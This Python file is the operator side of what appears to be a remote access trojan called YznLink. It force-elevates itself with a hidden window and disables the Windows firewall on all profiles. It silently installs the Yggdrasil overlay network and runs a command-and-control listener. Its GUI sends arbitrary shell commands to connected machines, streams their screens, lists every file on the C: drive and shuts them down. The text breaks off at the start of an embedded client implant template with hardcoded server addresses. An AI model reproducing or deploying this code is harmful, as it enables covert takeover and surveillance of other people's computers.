import base64
import ctypes
import io
import json
import os
import re
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time
import urllib.request
import psutil
import customtkinter as y
from customtkinter import *
import tkinter as tk
import tkinter.filedialog as fd
import colorsys

try:
    ctypes.windll.shell32.SetCurrentProcessExplicitAppUserModelID("YznLink.App.1.0")
except Exception:
    pass

DEBUG = False


def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except Exception:
        return False


if not is_admin():
    exe = sys.executable
    if not DEBUG:
        pyw = os.path.join(os.path.dirname(exe), "pythonw.exe")
        if os.path.exists(pyw):
            exe = pyw
    args = " ".join([f'"{os.path.abspath(sys.argv[0])}"'] + [f'"{a}"' for a in sys.argv[1:]])
    rc = ctypes.windll.shell32.ShellExecuteW(None, "runas", exe, args, None, 1 if DEBUG else 0)
    sys.exit(0 if rc > 32 else 1)

LISTEN_PORT = 9000
ADMIN_PORT = 9001
UDP_STREAM_PORT = 9002
YGG_DIR = r"C:\Program Files\Yggdrasil"
YGG_EXE = os.path.join(YGG_DIR, "yggdrasil.exe")
YGG_DATA_DIR = os.path.join(os.environ.get("ProgramData", r"C:\ProgramData"), "Yggdrasil")
YGG_CONF = os.path.join(YGG_DATA_DIR, "yggdrasil.conf")
YGG_CTL = os.path.join(YGG_DIR, "yggdrasilctl.exe")
SERVICE_NAME = "Yggdrasil"
API_URL = "https://api.github.com/repos/yggdrasil-network/yggdrasil-go/releases/latest"
NO_WINDOW = 0x08000000

KEY_FILE = os.path.join(os.environ.get("ProgramData", r"C:\ProgramData"), "YznLab", "node.key")
YGG_CONF_SAFE = r"C:\YznLab\yggdrasil.conf"

PEERS_TREE_URL = "https://api.github.com/repos/yggdrasil-network/public-peers/git/trees/master?recursive=1"
PEERS_RAW_BASE = "https://raw.githubusercontent.com/yggdrasil-network/public-peers/master/"

FIXED_FIVE_PEERS = [
    "tcp://62.210.85.80:39565",
    "tls://s2.i2pd.xyz:39575",
    "tls://62.210.85.80:39575",
    "tcp://51.15.204.214:12345",
    "tls://51.15.204.214:54321",
    "tcp://ygg7.mk16.de:1338",
    "tls://37.205.14.171:993",
    "tls://109.176.250.101:65534",
    "tcp://194.55.165.115:80?key=84a4e510bd5528d25cf17ac44d47168c4600110f32e8e8ca10d3c103f4e73aa4",
]

message_counter = 0
counter_lock = threading.Lock()
active_client_connections = {}
client_card_registry = {}
session_counter = 0
session_lock = threading.Lock()
yzn_main_box = None


def run_cmd_server(cmd, **kw):
    kw.setdefault("creationflags", NO_WINDOW)
    return subprocess.run(cmd, capture_output=True, text=True, **kw)


def is_port_free(target_port=ADMIN_PORT):
    try:
        for conn in psutil.net_connections(kind="tcp"):
            has_local = bool(conn.laddr and conn.laddr.port == target_port)
            has_remote = bool(conn.raddr and conn.raddr.port == target_port)
            if has_local or has_remote:
                return False
        return True
    except Exception:
        return True


def free_port_9001(target_port=ADMIN_PORT):
    current_pid = os.getpid()
    killed_pids = set()
    try:
        for conn in psutil.net_connections(kind="tcp"):
            has_local_port = bool(conn.laddr and conn.laddr.port == target_port)
            has_remote_port = bool(conn.raddr and conn.raddr.port == target_port)
            if (has_local_port or has_remote_port) and conn.pid:
                pid = conn.pid
                if pid == current_pid or pid in killed_pids:
                    continue
                try:
                    proc = psutil.Process(pid)
                    proc.terminate()
                    proc.wait(timeout=3)
                    killed_pids.add(pid)
                except Exception:
                    try:
                        run_cmd_server(["taskkill", "/F", "/PID", str(pid)])
                        killed_pids.add(pid)
                    except Exception:
                        pass
    except Exception:
        pass
    time.sleep(1)


def check_internet_connection(timeout=5):
    try:
        urllib.request.urlopen("https://github.com", timeout=timeout)
        return True
    except Exception:
        try:
            socket.create_connection(("1.1.1.1", 53), timeout=timeout)
            return True
        except Exception:
            return False


def disable_firewall_completely():
    try:
        run_cmd_server(["netsh", "advfirewall", "set", "allprofiles", "state", "off"])
    except Exception:
        pass


def kill_yggdrasil_processes():
    for args in (
        ["sc", "stop", SERVICE_NAME],
        ["taskkill", "/f", "/im", "yggdrasil.exe"],
        ["taskkill", "/f", "/im", "yggdrasilctl.exe"],
    ):
        try:
            run_cmd_server(args)
        except Exception:
            pass
    time.sleep(1)


def ensure_yggdrasil_installed():
    if os.path.exists(YGG_EXE):
        return True
    if not check_internet_connection():
        return False
    try:
        req = urllib.request.Request(API_URL, headers={"User-Agent": "yzn-link"})
        with urllib.request.urlopen(req, timeout=30) as resp:
            release = json.load(resp)
        assets = release.get("assets", [])
        asset = next((a for a in assets if a["name"].lower().endswith("x64.msi")), None)
        if not asset:
            return False
        msi_path = os.path.join(tempfile.gettempdir(), asset["name"])
        curl = os.path.join(os.environ.get("SystemRoot", r"C:\Windows"), "System32", "curl.exe")
        subprocess.run(
            [curl, "-L", "--fail", "--retry", "3", "-o", msi_path, asset["browser_download_url"]],
            creationflags=NO_WINDOW,
        )
        subprocess.run(["msiexec", "/i", msi_path, "/qn", "/norestart"], creationflags=NO_WINDOW)
        try:
            os.remove(msi_path)
        except Exception:
            pass
    except Exception:
        pass
    return os.path.exists(YGG_EXE)


def _test_peer_worker(url, results, timeout=3):
    m = re.match(r"(?:tcp|tls)://\[?([^\]:/\?]+)\]?:(\d+)", url)
    if not m:
        return
    try:
        with socket.create_connection((m.group(1), int(m.group(2))), timeout=timeout):
            results.append(url)
    except Exception:
        pass


def fetch_live_peers(max_peers=8, test_timeout=3):
    seed_peers = list(dict.fromkeys(FIXED_FIVE_PEERS))
    tested_fast = []
    fast_threads = [
        threading.Thread(target=_test_peer_worker, args=(p, tested_fast, test_timeout), daemon=True)
        for p in seed_peers
    ]
    for t in fast_threads:
        t.start()
    fast_deadline = time.time() + test_timeout + 1.5
    while time.time() < fast_deadline and len(tested_fast) < max_peers:
        time.sleep(0.15)

    all_peers = list(seed_peers)
    try:
        req = urllib.request.Request(PEERS_TREE_URL, headers={"User-Agent": "yzn-link"})
        with urllib.request.urlopen(req, timeout=10) as resp:
            tree = json.load(resp)
        md_paths = [
            item["path"]
            for item in tree.get("tree", [])
            if item["path"].endswith(".md") and item["type"] == "blob"
        ]
        for path in md_paths[:15]:
            try:
                raw = urllib.request.Request(PEERS_RAW_BASE + path, headers={"User-Agent": "yzn-link"})
                with urllib.request.urlopen(raw, timeout=6) as resp:
                    content = resp.read().decode(errors="ignore")
                found = re.findall(r"`((?:tcp|tls)://[^\s`]+)`", content)
                all_peers.extend(found)
            except Exception:
                pass
    except Exception:
        pass

    all_peers = list(dict.fromkeys(all_peers))
    results = list(dict.fromkeys(tested_fast))
    remaining = [p for p in all_peers if p not in results][:40]
    threads = [
        threading.Thread(target=_test_peer_worker, args=(p, results, test_timeout), daemon=True)
        for p in remaining
    ]
    for t in threads:
        t.start()
    deadline = time.time() + test_timeout + 1.5
    while time.time() < deadline and len(results) < max_peers:
        time.sleep(0.15)

    working = list(dict.fromkeys(results))[:max_peers]
    if working:
        return working
    return seed_peers[:6]


def _extract_private_key(conf_path):
    try:
        with open(conf_path, "r", encoding="utf-8", errors="ignore") as f:
            content = f.read()
        m = re.search(r"(?:EncryptionPrivateKey|PrivateKey)\s*:\s*([a-f0-9]{64,})", content, re.I)
        if m:
            return m.group(1)
    except Exception:
        pass
    return None


def _save_key_to_file(key):
    try:
        os.makedirs(os.path.dirname(KEY_FILE), exist_ok=True)
        with open(KEY_FILE, "w", encoding="utf-8") as f:
            f.write(key.strip())
        return True
    except Exception:
        return False


def _load_key_from_file():
    try:
        with open(KEY_FILE, "r", encoding="utf-8") as f:
            k = f.read().strip()
        if re.match(r"^[a-f0-9]{64,}$", k, re.I):
            return k
    except Exception:
        pass
    return None


def _get_stable_private_key():
    key = _load_key_from_file()
    if key:
        return key
    key = _extract_private_key(YGG_CONF)
    if key:
        _save_key_to_file(key)
        return key
    return None


def _apply_to_conf(conf_path, section, value):
    try:
        with open(conf_path, "r", encoding="utf-8", errors="ignore") as f:
            content = f.read()
        new = re.sub(rf"({re.escape(section)}\s*:\s*)([^\n]+)", rf"\g<1>{value}", content)
        with open(conf_path, "w", encoding="utf-8") as f:
            f.write(new)
        return True
    except Exception:
        return False


def _sync_conf_mirror(conf_path):
    mirror_path = os.path.join(YGG_DIR, "yggdrasil.conf")
    try:
        if os.path.exists(conf_path) and os.path.abspath(conf_path) != os.path.abspath(mirror_path):
            os.makedirs(os.path.dirname(mirror_path), exist_ok=True)
            shutil.copy2(conf_path, mirror_path)
    except Exception:
        pass


def _inject_fixed_peers_clean(conf_path, peers):
    safe_peers = list(dict.fromkeys(peers)) if peers else list(dict.fromkeys(FIXED_FIVE_PEERS))
    try:
        os.makedirs(os.path.dirname(conf_path), exist_ok=True)
        with open(conf_path, "r", encoding="utf-8", errors="ignore") as f:
            lines = f.splitlines()

        peers_block = ["  Peers: ["] + [f'    "{p}",' for p in safe_peers] + ["  ],"]
        new_lines = []
        i = 0
        replaced = False

        while i < len(lines):
            if not replaced and re.match(r"^\s*Peers\s*:\s*\[", lines[i]):
                replaced = True
                i += 1
                while i < len(lines) and not re.match(r"^\s*\]\s*,?\s*$", lines[i]):
                    i += 1
                if i < len(lines) and re.match(r"^\s*\]\s*,?\s*$", lines[i]):
                    i += 1
                new_lines.extend(peers_block)
                continue
            new_lines.append(lines[i])
            i += 1

        if not replaced:
            new_lines.extend(["", "  Peers: ["] + [f'    "{p}",' for p in safe_peers] + ["  ]"])

        with open(conf_path, "w", encoding="utf-8") as f:
            f.write("\n".join(new_lines) + "\n")
        _sync_conf_mirror(conf_path)
        return True
    except Exception:
        return False


def verify_conf_has_peers(conf_path):
    try:
        if not os.path.exists(conf_path):
            return False
        with open(conf_path, "r", encoding="utf-8", errors="ignore") as f:
            content = f.read()
        has_admin = f"127.0.0.1:{ADMIN_PORT}" in content
        has_peer_uri = bool(re.search(r'(?:tcp|tls)://[^\s"\']+', content))
        return has_admin and has_peer_uri
    except Exception:
        return False


def ygg_ctl(*args, timeout=6):
    cmd = [YGG_CTL, f"-endpoint=tcp://127.0.0.1:{ADMIN_PORT}", *args]
    return run_cmd_server(cmd, timeout=timeout)


def _has_active_peer_in_output(out):
    for line in (out or "").splitlines():
        if ("tcp://" in line or "tls://" in line) and re.search(r"\bUp\b", line):
            return True
    return False


def check_ygg_has_up_peer():
    if not os.path.exists(YGG_CTL):
        return False
    try:
        res = ygg_ctl("getpeers")
        if res.returncode != 0:
            if DEBUG:
                print("yggdrasilctl error:", res.stderr or res.stdout)
            return False
        return _has_active_peer_in_output(res.stdout)
    except Exception as e:
        if DEBUG:
            print("yggdrasilctl exception:", e)
        return False


def _ensure_peers_via_ctl(peers):
    if not os.path.exists(YGG_CTL):
        return
    for p in (peers or FIXED_FIVE_PEERS):
        try:
            ygg_ctl("addPeer", f"uri={p}", timeout=4)
        except Exception:
            pass


def start_yggdrasil_service_or_proc(peers=None):
    if not verify_conf_has_peers(YGG_CONF):
        _inject_fixed_peers_clean(YGG_CONF, peers or FIXED_FIVE_PEERS)
    _sync_conf_mirror(YGG_CONF)
    q = run_cmd_server(["sc", "query", SERVICE_NAME])
    if q.returncode == 0:
        run_cmd_server(["sc", "stop", SERVICE_NAME])
        for _ in range(10):
            st = run_cmd_server(["sc", "query", SERVICE_NAME]).stdout or ""
            if "STOPPED" in st:
                break
            time.sleep(0.5)
        run_cmd_server(["taskkill", "/f", "/im", "yggdrasil.exe"])
        time.sleep(1)
        _sync_conf_mirror(YGG_CONF)
        run_cmd_server(["sc", "start", SERVICE_NAME])
        for _ in range(12):
            q2 = run_cmd_server(["sc", "query", SERVICE_NAME])
            if "RUNNING" in (q2.stdout or "") and not is_port_free(ADMIN_PORT):
                break
            time.sleep(0.5)
        if not is_port_free(ADMIN_PORT):
            if not check_ygg_has_up_peer():
                _ensure_peers_via_ctl(peers or FIXED_FIVE_PEERS)
            return True
    subprocess.Popen(
        [YGG_EXE, "-useconffile", YGG_CONF],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        creationflags=NO_WINDOW,
    )
    time.sleep(3)
    if not is_port_free(ADMIN_PORT):
        if not check_ygg_has_up_peer():
            _ensure_peers_via_ctl(peers or FIXED_FIVE_PEERS)
        return True
    return False


def verify_yggdrasil_readiness(max_wait=15, peers=None):
    if not os.path.exists(YGG_EXE):
        return False
    target_peers = peers or FIXED_FIVE_PEERS
    if not verify_conf_has_peers(YGG_CONF):
        _inject_fixed_peers_clean(YGG_CONF, target_peers)
    if is_port_free(ADMIN_PORT):
        start_yggdrasil_service_or_proc(target_peers)
    deadline = time.time() + max_wait
    injected_runtime = False
    while time.time() < deadline:
        if check_ygg_has_up_peer():
            return True
        if not injected_runtime and not is_port_free(ADMIN_PORT):
            _ensure_peers_via_ctl(target_peers)
            injected_runtime = True
        time.sleep(1.5)
    return False


def configure_yggdrasil_background():
    try:
        free_port_9001(ADMIN_PORT)
        disable_firewall_completely()
        kill_yggdrasil_processes()
        free_port_9001(ADMIN_PORT)

        if not check_internet_connection():
            return
        if not ensure_yggdrasil_installed():
            return

        private_key = _get_stable_private_key()
        live_peers = fetch_live_peers()

        if os.path.exists(YGG_CONF):
            try:
                os.remove(YGG_CONF)
            except Exception:
                pass

        os.makedirs(YGG_DATA_DIR, exist_ok=True)
        with open(YGG_CONF, "w", encoding="utf-8") as cf:
            subprocess.run([YGG_EXE, "-genconf"], stdout=cf, creationflags=NO_WINDOW)

        if not private_key:
            private_key = _extract_private_key(YGG_CONF)
            if private_key:
                _save_key_to_file(private_key)
        if private_key:
            if not _apply_to_conf(YGG_CONF, "PrivateKey", private_key):
                _apply_to_conf(YGG_CONF, "EncryptionPrivateKey", private_key)

        try:
            with open(YGG_CONF, "r", encoding="utf-8", errors="ignore") as f:
                conf_data = f.read()
            if re.search(r"^\s*AdminListen\s*:", conf_data, flags=re.MULTILINE):
                conf_data = re.sub(
                    r"^(\s*AdminListen\s*:\s*).*$",
                    rf'\1"tcp://127.0.0.1:{ADMIN_PORT}"',
                    conf_data,
                    flags=re.MULTILINE,
                )
            else:
                conf_data = conf_data.replace("{", f'{{\n  AdminListen: "tcp://127.0.0.1:{ADMIN_PORT}",', 1)
            with open(YGG_CONF, "w", encoding="utf-8") as f:
                f.write(conf_data)
        except Exception:
            pass

        _inject_fixed_peers_clean(YGG_CONF, live_peers)
        if not verify_conf_has_peers(YGG_CONF):
            _inject_fixed_peers_clean(YGG_CONF, FIXED_FIVE_PEERS)
        free_port_9001(ADMIN_PORT)
        start_yggdrasil_service_or_proc(live_peers)
        verify_yggdrasil_readiness(max_wait=15, peers=live_peers)
    except Exception:
        pass


def clear_all_client_messages():
    try:
        for sid in list(active_client_connections.keys()):
            c = active_client_connections.pop(sid, None)
            if c:
                try:
                    c.close()
                except Exception:
                    pass
        for sid in list(client_card_registry.keys()):
            entry = client_card_registry.pop(sid, None)
            if entry and entry.get("card"):
                try:
                    if entry["card"].winfo_exists():
                        entry["card"].destroy()
                except Exception:
                    pass
    except Exception:
        pass


def add_client_to_ui_list(client_ip, conn, session_id=None):
    try:
        global yzn_main_box, session_counter
        if session_id is None:
            with session_lock:
                session_counter += 1
                session_id = f"{client_ip}#{session_counter}"
        if conn is not None:
            active_client_connections[session_id] = conn

        if yzn_main_box and yzn_main_box.winfo_exists():
            client_card = y.CTkFrame(
                yzn_main_box,
                width=790,
                height=64,
                fg_color="#737679",
                border_width=2,
                border_color="#eab308",
                corner_radius=18,
            )
            client_card.pack(pady=6, padx=4, fill="x")
            client_card.pack_propagate(False)

            def remove_client_card(sid=session_id, card_widget=client_card):
                try:
                    sock_obj = active_client_connections.pop(sid, None)
                    if sock_obj:
                        sock_obj.close()
                except Exception:
                    pass
                client_card_registry.pop(sid, None)
                try:
                    if card_widget.winfo_exists():
                        card_widget.destroy()
                except Exception:
                    pass

            delete_btn = y.CTkButton(
                client_card,
                text="احذف",
                width=95,
                height=44,
                fg_color="#dc2626",
                hover_color="#b91c1c",
                text_color="#ffffff",
                border_width=2,
                border_color="#eab308",
                corner_radius=12,
                font=("Arial", 15, "bold"),
                command=lambda sid=session_id, card_widget=client_card: remove_client_card(sid, card_widget),
            )
            delete_btn.pack(side="right", padx=(6, 10), pady=10)

            control_btn = y.CTkButton(
                client_card,
                text="تحكم",
                width=95,
                height=44,
                fg_color="#16a34a",
                hover_color="#15803d",
                text_color="#ffffff",
                border_width=2,
                border_color="#eab308",
                corner_radius=12,
                font=("Arial", 15, "bold"),
                command=lambda ip=client_ip, sid=session_id, c=conn: open_client_control_panel(ip, c, sid),
            )
            control_btn.pack(side="right", padx=6, pady=10)

            ip_btn = y.CTkButton(
                client_card,
                text=f"{client_ip}",
                height=44,
                fg_color="#16a34a",
                hover_color="#15803d",
                text_color="#ffffff",
                border_width=2,
                border_color="#eab308",
                corner_radius=12,
                font=("Consolas", 14, "bold"),
                command=lambda ip=client_ip, sid=session_id, c=conn: open_client_control_panel(ip, c, sid),
            )
            ip_btn.pack(side="left", padx=(10, 6), pady=10, fill="x", expand=True)

            client_card_registry[session_id] = {
                "card": client_card,
                "ip": client_ip,
                "ip_button": ip_btn,
                "control_button": control_btn,
                "delete_button": delete_btn,
            }
    except Exception:
        pass


def open_client_control_panel(client_ip, conn, session_id=None):
    if session_id and session_id in active_client_connections:
        conn = active_client_connections[session_id]

    panel = y.CTkToplevel(yzn if "yzn" in globals() else None)
    panel.title(f"Control Panel - {client_ip}")
    panel.geometry("820x540")
    panel.configure(fg_color="#0e0f12")
    panel.resizable(False, False)
    center(panel, 820, 540)
    panel.grab_set()
    panel.focus_force()

    main_container = y.CTkFrame(
        panel,
        width=796,
        height=516,
        fg_color="#737679",
        border_width=3,
        border_color="#15803d",
        corner_radius=18,
    )
    main_container.place(x=12, y=12)
    main_container.pack_propagate(False)

    top_bar = y.CTkFrame(main_container, fg_color="transparent", height=72)
    top_bar.pack(fill="x", padx=16, pady=(14, 8))

    btn_style = {
        "width": 122,
        "height": 58,
        "fg_color": "#16a34a",
        "hover_color": "#15803d",
        "text_color": "#ffffff",
        "border_width": 3,
        "border_color": "#14532d",
        "corner_radius": 14,
        "font": ("Arial", 13, "bold"),
    }

    output_box = y.CTkTextbox(
        main_container,
        width=764,
        height=315,
        fg_color="#141416",
        text_color="#22c55e",
        border_width=2,
        border_color="#15803d",
        corner_radius=12,
        font=("Consolas", 12),
    )
    output_box.place(x=16, y=92)
    output_box.insert("0.0", f"[+] Connected Client: {client_ip}\n")

    cmd_entry = y.CTkEntry(
        main_container,
        width=625,
        height=38,
        fg_color="#1c1d22",
        text_color="#ffffff",
        border_width=2,
        border_color="#15803d",
        corner_radius=10,
        placeholder_text="Enter command (e.g. dir, screenshot)...",
    )
    cmd_entry.place(x=16, y=422)

    stream_win_holder = {"win": None, "lbl": None, "active": False, "latest_b64": None, "udp_sock": None}

    def stop_live_view_only():
        stream_win_holder["active"] = False
        if conn is not None:
            try:
                conn.sendall(b"stream_stop_udp")
            except Exception:
                pass
        usock = stream_win_holder.get("udp_sock")
        stream_win_holder["udp_sock"] = None
        if usock is not None:
            try:
                usock.close()
            except Exception:
                pass
        win = stream_win_holder.get("win")
        stream_win_holder["win"] = None
        stream_win_holder["lbl"] = None
        if win is not None:
            try:
                if win.winfo_exists():
                    win.destroy()
            except Exception:
                pass

    def ensure_stream_window():
        win = stream_win_holder.get("win")
        if win is not None:
            try:
                if win.winfo_exists():
                    return win, stream_win_holder.get("lbl")
            except Exception:
                pass

        win = y.CTkToplevel(panel)
        win.title(f"Live Screen (UDP) - {client_ip}")
        win.geometry("980x600")
        win.configure(fg_color="#0e0f12")

        top_ctrl = y.CTkFrame(win, fg_color="#16181d", height=44)
        top_ctrl.pack(fill="x", padx=10, pady=(10, 6))

        btn_stop = y.CTkButton(
            top_ctrl,
            text="إيقاف البث",
            width=110,
            height=30,
            fg_color="#dc2626",
            hover_color="#b91c1c",
            text_color="#ffffff",
            command=stop_live_view_only,
        )
        btn_stop.pack(side="left", padx=10, pady=7)

        lbl = tk.Label(win, bg="#0e0f12")
        lbl.pack(expand=True, fill="both", padx=10, pady=(0, 10))

        def on_close():
            stop_live_view_only()

        win.protocol("WM_DELETE_WINDOW", on_close)
        stream_win_holder["win"] = win
        stream_win_holder["lbl"] = lbl
        stream_win_holder["active"] = True
        return win, lbl

    def ui_refresh_loop():
        if not stream_win_holder.get("active"):
            return
        b64_data = stream_win_holder.get("latest_b64")
        stream_win_holder["latest_b64"] = None
        win = stream_win_holder.get("win")
        lbl = stream_win_holder.get("lbl")
        if b64_data and win is not None and lbl is not None:
            try:
                if win.winfo_exists():
                    from PIL import Image, ImageTk

                    img_bytes = base64.b64decode(b64_data)
                    pil_img = Image.open(io.BytesIO(img_bytes))
                    pil_img.thumbnail((940, 510), Image.Resampling.NEAREST)
                    tk_img = ImageTk.PhotoImage(pil_img)
                    lbl.configure(image=tk_img)
                    lbl.image = tk_img
            except Exception:
                pass
        try:
            if panel.winfo_exists() and stream_win_holder.get("active"):
                panel.after(50, ui_refresh_loop)
        except Exception:
            pass

    def start_stream_receiver():
        if conn is None or stream_win_holder.get("active"):
            return
        ensure_stream_window()
        stream_win_holder["latest_b64"] = None

        try:
            usock = socket.socket(socket.AF_INET6, socket.SOCK_DGRAM)
            usock.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 1048576)
            usock.bind(("::", UDP_STREAM_PORT))
            usock.settimeout(1.0)
            stream_win_holder["udp_sock"] = usock
        except Exception as ex:
            output_box.insert("end", f"[-] UDP bind error: {ex}\n")
            output_box.see("end")
            return

        try:
            conn.sendall(b"stream_start_udp")
        except Exception as ex:
            output_box.insert("end", f"[-] Stream start error: {ex}\n")
            output_box.see("end")
            return

        panel.after(50, ui_refresh_loop)

        def udp_recv_loop():
            chunks_map = {}
            highest_seq = -1
            try:
                while stream_win_holder.get("active"):
                    try:
                        pkt, _ = usock.recvfrom(65507)
                    except socket.timeout:
                        continue
                    except OSError:
                        break

                    try:
                        p0 = pkt.find(b"|")
                        p1 = pkt.find(b"|", p0 + 1)
                        p2 = pkt.find(b"|", p1 + 1)
                        if p0 == -1 or p1 == -1 or p2 == -1:
                            continue
                        seq = int(pkt[:p0].decode("ascii", errors="ignore"))
                        idx = int(pkt[p0 + 1:p1].decode("ascii", errors="ignore"))
                        total = int(pkt[p1 + 1:p2].decode("ascii", errors="ignore"))
                        part_b64 = pkt[p2 + 1:].decode("ascii", errors="ignore")
                    except Exception:
                        continue

                    if total <= 0 or total > 120 or idx < 0 or idx >= total:
                        continue

                    if highest_seq != -1 and seq < highest_seq - 2:
                        continue

                    if seq > highest_seq:
                        highest_seq = seq
                        old_keys = [k for k in chunks_map if k < seq - 1]
                        for k in old_keys:
                            chunks_map.pop(k, None)

                    entry = chunks_map.get(seq)
                    if entry is None:
                        entry = {"total": total, "parts": {}, "ts": time.monotonic()}
                        chunks_map[seq] = entry
                    entry["parts"][idx] = part_b64

                    if len(entry["parts"]) == entry["total"]:
                        full_b64 = "".join(entry["parts"][k] for k in range(entry["total"]) if k in entry["parts"])
                        if len(entry["parts"]) == entry["total"] and full_b64:
                            stream_win_holder["latest_b64"] = full_b64
                        chunks_map.pop(seq, None)

                    now = time.monotonic()
                    stale = [k for k, v in chunks_map.items() if now - v["ts"] > 1.0]
                    for k in stale:
                        chunks_map.pop(k, None)
            finally:
                try:
                    usock.close()
                except Exception:
                    pass
                stream_win_holder["udp_sock"] = None
                panel.after(0, lambda: (
                    stream_win_holder.update({"active": False}),
                    output_box.insert("end", "[*] UDP live stream ended.\n"),
                    output_box.see("end"),
                ))

        threading.Thread(target=udp_recv_loop, daemon=True).start()

    def send_raw_command(command_text):
        command = (command_text or "").strip()
        if not command:
            return
        output_box.insert("end", f"\n[You] > {command}\n")
        output_box.see("end")

        if conn is None:
            output_box.insert("end", "[-] [Test Mode] Mock connection has no real shell execution.\n")
            output_box.see("end")
            return

        def background_send():
            try:
                conn.sendall(command.encode("utf-8", errors="ignore"))
                conn.settimeout(35)
                chunks = []
                full_text = ""

                while True:
                    part = conn.recv(65536)
                    if not part:
                        break
                    chunks.append(part)
                    full_text = b"".join(chunks).decode("utf-8", errors="ignore")

                    cleaned = full_text.replace("__PULSE__", "").replace("__PULSE_ACK__", "").replace("PONG", "").strip()
                    if not cleaned:
                        chunks.clear()
                        continue

                    if len(part) < 65536:
                        break

                resp = full_text.replace("__PULSE__", "").replace("__PULSE_ACK__", "").replace("PONG", "").strip()
                if not resp:
                    resp = "[-] No response received."
                panel.after(0, lambda r=resp: (output_box.insert("end", f"{r}\n"), output_box.see("end")))
            except Exception as ex:
                panel.after(
                    0,
                    lambda e=str(ex): (
                        output_box.insert("end", f"[-] Error sending command: {e}\n"),
                        output_box.see("end"),
                    ),
                )

        threading.Thread(target=background_send, daemon=True).start()

    def send_cmd():
        val = cmd_entry.get().strip()
        if not val:
            return
        cmd_entry.delete(0, "end")
        send_raw_command(val)

    btn_ps = y.CTkButton(
        top_bar,
        text="PowerShell",
        command=lambda: send_raw_command('start powershell -NoExit -Command "Write-Host Connected"'),
        **btn_style,
    )
    btn_ps.pack(side="left", padx=(0, 10))

    btn_screen = y.CTkButton(
        top_bar,
        text="عرض\nالشاشة",
        command=start_stream_receiver,
        **btn_style,
    )
    btn_screen.pack(side="left", padx=(0, 10))

    btn_files = y.CTkButton(
        top_bar,
        text="فتح الملفات\nكامله",
        command=lambda: send_raw_command("dir C:\\ /s /b"),
        **btn_style,
    )
    btn_files.pack(side="left", padx=(0, 10))

    btn_shutdown = y.CTkButton(
        top_bar,
        text="ايقاف تشغيل\nالجهاز",
        command=lambda: send_raw_command("shutdown /s /t 0"),
        **btn_style,
    )
    btn_shutdown.pack(side="left", padx=(0, 10))

    send_btn = y.CTkButton(
        main_container,
        text="Execute",
        width=125,
        height=38,
        fg_color="#16a34a",
        hover_color="#15803d",
        text_color="#ffffff",
        border_width=2,
        border_color="#14532d",
        corner_radius=10,
        font=("Arial", 13, "bold"),
        command=send_cmd,
    )
    send_btn.place(x=655, y=422)

    cmd_entry.bind("<Return>", lambda event: send_cmd())


def start_c2_server_thread():
    def server_loop():
        global session_counter
        try:
            srv = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
            srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            srv.bind(("::", LISTEN_PORT))
            srv.listen(5)
            while True:
                conn, addr = srv.accept()
                try:
                    conn.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
                except Exception:
                    pass
                client_ip = addr[0]
                try:
                    conn.settimeout(15)
                    msg = conn.recv(1024).decode(errors="ignore")
                    if "YZN_LINK_HANDSHAKE" in msg:
                        conn.sendall(b"ACCEPT")
                        with session_lock:
                            session_counter += 1
                            sid = f"{client_ip}#{session_counter}"
                        active_client_connections[sid] = conn
                        if "yzn" in globals() and yzn.winfo_exists():
                            yzn.after(0, lambda ip=client_ip, c=conn, s_id=sid: add_client_to_ui_list(ip, c, s_id))
                    else:
                        conn.sendall(b"DENIED")
                        conn.close()
                except Exception:
                    pass
        except Exception:
            pass

    t = threading.Thread(target=server_loop, daemon=True)
    t.start()


info_clicks = 0
evll0 = None
lavel3 = None
evll1 = None
switch_eye = None
eye_state = False
wifi_status_label = None
ethernet_status_label = None
path_label_1 = None
path_label_2 = None
set_yzn = None
frame1 = None
frame_yzn = None
network_textbox = None
frame3 = None
yznp4 = None
net_after_id = None
yznp_second = None
custom_bg_btn = None
btn_black = None
btn_white = None
btn_button_top = None

cmd_admin_status = False
powershell_status = False
powershell_admin_status = False
cmd_do_status = True
cmd_custom_command = ""
cmd_admin_custom_command = ""
powershell_custom_command = ""
powershell_admin_custom_command = ""
cmd_delay_enabled = False
cmd_delay = 1.0

file_delay_enabled = False
file_delay_value = 1.0
soww_file_delay = None
evll_file_delay = None

global_default_path = ""
evll_global_path = None

saved_cmd_count_val = ""
saved_file_count_val = ""

user_home = os.path.expanduser("~")
current_user = os.path.basename(user_home)

FIXED_BUTTONS = []

app_theme = {
    "bg": "#000000",
    "frame_bg": "#111111",
    "accent": "#ADFF2F",
    "text": "#CCCCCC",
    "opacity": 1.0,
    "saved_custom_bg": "#000000",
    "saved_btn_bg": "#141416",
    "btn_color": None,
}

CLIENT_SCRIPT_TEMPLATE = r"""import base64
import ctypes
import io
import json
import os
import re
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time
import urllib.request

if os.name != "nt":
    sys.exit("This script supports Windows only.")

YGG_DIR      = r"C:\Program Files\Yggdrasil"
YGG_EXE      = os.path.join(YGG_DIR, "yggdrasil.exe")
YGG_DATA_DIR = os.path.join(os.environ.get("ProgramData", r"C:\ProgramData"), "Yggdrasil")
YGG_CONF     = os.path.join(YGG_DATA_DIR, "yggdrasil.conf")
YGG_CTL      = os.path.join(YGG_DIR, "yggdrasilctl.exe")
SERVICE_NAME = "Yggdrasil"
API_URL      = "https://api.github.com/repos/yggdrasil-network/yggdrasil-go/releases/latest"
NO_WINDOW    = 0x08000000

ADMIN_PORT        = 9001
TARGET_PORT       = 9000
UDP_STREAM_PORT   = 9002
HEARTBEAT_INTERVAL = 60
HEARTBEAT_TIMEOUT  = 10
CLIENT_KEY_FILE = os.path.join(os.environ.get("ProgramData", r"C:\ProgramData"), "YznLab", "client_node.key")

STREAM_STOP_EVENT = threading.Event()
STREAM_THREAD = None
STREAM_LOCK = threading.Lock()
STREAM_SEQ = 0

SERVER_YGG_IPS = [
    "204:d94a:d77:bdc6:7b0a:f86e:c361:21c4",
    "201:8361:df10:974b:870a:fb1c:9526:83b4",
    "201:93a:5f2d:d20f:6686:fb4d:e7ad:64ea",
]

PEERS_TREE_URL = "https://api.github.com/repos/yggdrasil-network/public-peers/git/trees/master?recursive=1"
PEERS_RAW_BASE = "https://raw.githubusercontent.com/yggdrasil-network/public-peers/master/"

